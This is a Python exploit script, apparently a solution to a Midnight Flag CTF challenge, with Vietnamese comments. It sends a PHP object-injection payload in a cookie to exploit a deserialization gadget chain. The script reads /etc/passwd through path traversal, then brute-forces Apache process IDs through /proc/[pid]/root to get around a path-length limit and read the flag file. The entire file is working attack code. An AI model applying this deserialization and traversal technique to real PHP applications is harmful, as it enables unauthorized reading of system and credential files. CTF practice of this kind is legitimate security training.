import requests
import urllib.parse
import re
import sys

# Thay đổi URL Server CTF của bạn tại đây
TARGET_URL = "http://dyn-01.midnightflag.fr:10263/"

def generate_payload():
    # Sử dụng đầy đủ các properties để tránh Fatal Error khi gọi getName()
    baker_obj = 'O:5:"baker":2:{s:7:"\x00*\x00name";s:6:"hacker";s:8:"\x00*\x00flans";a:0:{}}'
    
    clash_obj = (
        'O:5:"clash":4:{'
        's:8:"\x00*\x00flan1";' + baker_obj + 
        's:8:"\x00*\x00flan2";' + baker_obj + 
        's:13:"\x00*\x00winnerName";s:1:"A";'
        's:16:"\x00*\x00resultDetails";s:1:"B";'
        '}'
    )
    
    flan_obj = 'O:4:"flan":1:{s:7:"\x00*\x00name";' + clash_obj + '}'
    return flan_obj

def test_payload(session, path, desc):
    params = {"side": "ClashSummaryByUuid", "args": path}
    
    # BẮT BUỘC: Phải URL Encode các null-bytes để không bị rớt ở HTTP Header
    encoded_payload = urllib.parse.quote(generate_payload())
    headers = {"Cookie": f"flans={encoded_payload}"}
    
    try:
        response = session.get(TARGET_URL, params=params, headers=headers, timeout=5)
        match = re.search(r'<!--Flan (.*?) may be out of date\.-->', response.text, re.DOTALL)
        if match:
            content = match.group(1).strip()
            if "Clash: hacker" in content:
                try:
                    file_content = content.split("hacker (")[1].split(" side) vs")[0]
                    # Nếu nội dung là string rỗng (đọc trúng file không tồn tại), return False
                    if len(file_content.strip()) > 0 and "red" not in file_content:
                        print(f"\n[+] {desc} -> THÀNH CÔNG!")
                        print("=" * 50)
                        print(file_content.strip())
                        print("=" * 50)
                        return True
                except:
                    pass
    except Exception as e:
        pass
    return False

def pwn():
    session = requests.Session()
    print("[*] Đang khởi tạo session...")
    session.post(TARGET_URL, data={"baker_name": "hacker"})

    print("[*] 1. Kiểm tra Gadget Chain (Đọc /etc/passwd)...")
    # 23 dấu ../ sẽ tương ứng với 22 dấu trong stack do hàm joinpath tự pop 1 cái của 'records/'
    # 22 * 3 = 66 chars. (Còn lại 34 cho đường dẫn thực tế).
    passwd_path = "../" * 31 + "etc/passwd"  # 30 * 3 + 10 = 100
    if not test_payload(session, passwd_path, "/etc/passwd"):
        print("[-] Gadget Chain thất bại. Hãy kiểm tra URL.")
        sys.exit(1)

    print("\n[*] 2. Gadget Chain hoạt động. Đang Brute-force PID Apache để bypass Truncation (100 chars)...")
    print("[*] Vui lòng chờ vài giây...")

    # Cách 1: PID 2 chữ số (10 -> 99)
    # Cần 2 lần proc/[pid]/root/ (13+13=26 chars) + flag.txt (8) = 34 chars.
    # Cộng với 22 lần ../ (66 chars) = Đúng 100 chars.
    for pid in range(10, 100):
        flag_path_2_digit = "../" * 23 + f"proc/{pid}/root/proc/{pid}/root/flag.txt"
        if test_payload(session, flag_path_2_digit, f"Tìm thấy Flag qua tiến trình PID {pid}"):
            sys.exit(0)

    # Cách 2: PID 3 chữ số (100 -> 200)
    # Cần 1 lần proc/[pid]/root/ (14 chars) + flag.txt (8) = 22 chars.
    # Cộng với 26 lần ../ (78 chars) = Đúng 100 chars.
    for pid in range(100, 200):
        flag_path_3_digit = "../" * 27 + f"proc/{pid}/root/flag.txt"
        if test_payload(session, flag_path_3_digit, f"Tìm thấy Flag qua tiến trình PID {pid}"):
            sys.exit(0)

    print("\n[-] Không tìm thấy PID phù hợp. Flag có thể đã bị giấu đi.")

if __name__ == "__main__":
    pwn()